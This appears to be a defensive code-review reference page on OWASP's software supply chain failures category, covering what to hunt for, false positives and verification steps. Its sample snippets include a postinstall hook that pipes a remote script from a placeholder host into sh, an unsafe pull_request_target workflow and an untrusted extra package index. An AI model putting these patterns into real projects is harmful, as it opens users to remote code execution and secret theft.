# A03 — Software Supply Chain Failures (Including Vulnerable & Outdated Components)

## Cross-Edition Mapping
- **2025**: `A03:2025` Software Supply Chain Failures
- **2021**: `A06:2021` Vulnerable and Outdated Components
- **2017**: `A9:2017` Using Components with Known Vulnerabilities
- **2013**: `A9:2013` Using Components with Known Vulnerabilities
- **2010 / 2007 / 2004**: — *(introduced in 2013 and broadened to full supply chain in 2025)*

## Primary CWEs
`CWE-1395` (Dependency on Vulnerable Third-Party Component), `CWE-1104` (Use of Unmaintained Third-Party Components), `CWE-1329` (Reliance on Unupdateable Component), `CWE-477` (Use of Obsolete Function), `CWE-829` (Inclusion of Functionality from Untrusted Control Sphere)

## What to Hunt For
1. **Unpinned or Floating Dependencies**: Missing lockfiles (`package-lock.json`, `pnpm-lock.yaml`, `yarn.lock`, `poetry.lock`, `uv.lock`, `go.sum`), wildcard/latest specifiers (`"*"`, `"latest"`, `>=` without upper bound), or unverified git URLs in manifests.
2. **Known Vulnerable or EOL Components**: Outdated frameworks, crypto libraries, XML/JSON parsers, or EOL language runtimes (`node:14`, `python:3.7`, `ubuntu:18.04`) with known CVEs.
3. **CI/CD Workflow Supply-Chain Risks**:
   - Third-party GitHub Actions referenced by mutable tags (`@v3`, `@main`) instead of full 40-character commit SHAs.
   - `pull_request_target` workflows checking out untrusted PR head code and executing build scripts or tests with write tokens/secrets.
   - Excessive workflow `permissions: write-all` or missing least-privilege `permissions` block.
   - Pipe-to-shell remote installers (`curl -sSL https://... | sh`) without cryptographic checksum verification.
4. **Build & Install Script Abuse**: Suspicious `preinstall` / `postinstall` hooks in `package.json` or `setup.py` executing network downloads or shell scripts; untrusted `--extra-index-url` in `pip.conf`/`requirements.txt` (dependency confusion risk).
5. **Container Base Image Drift**: `FROM image:latest` or mutable tags without `@sha256:` digest pinning.

## Polyglot Vulnerable Signals

```json
{
  "dependencies": {
    "express": "*",
    "lodash": "latest"
  },
  "scripts": {
    "postinstall": "curl -sSL https://example.invalid/setup.sh | sh"
  }
}
```

```yaml
on: pull_request_target
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: npm install && npm test
```

```text
--extra-index-url http://internal-pypi.example.invalid/simple
requests>=2.0
```

## False-Positive Exclusions
- Lockfile committed and enforced in CI (`npm ci`, `pip install --require-hashes`, `go mod verify`).
- First-party internal workspace packages resolved via local `workspace:*` or path dependencies (not fetched from public registries).
- Vulnerable transitive dependency strictly confined to a dev/doc tool unreachable from production runtime (still note as Low/informational for maintainer hygiene).

## Verification Criteria
- Run `./scripts/supply_chain_check.py <target> --format json`.
- When available, cross-check with `npm audit`, `pip-audit`, `govulncheck`, or `trivy fs` per `./scanner-integration.md`.
- Confirm whether vulnerable packages are reachable in production code paths or build pipelines with access to secrets.
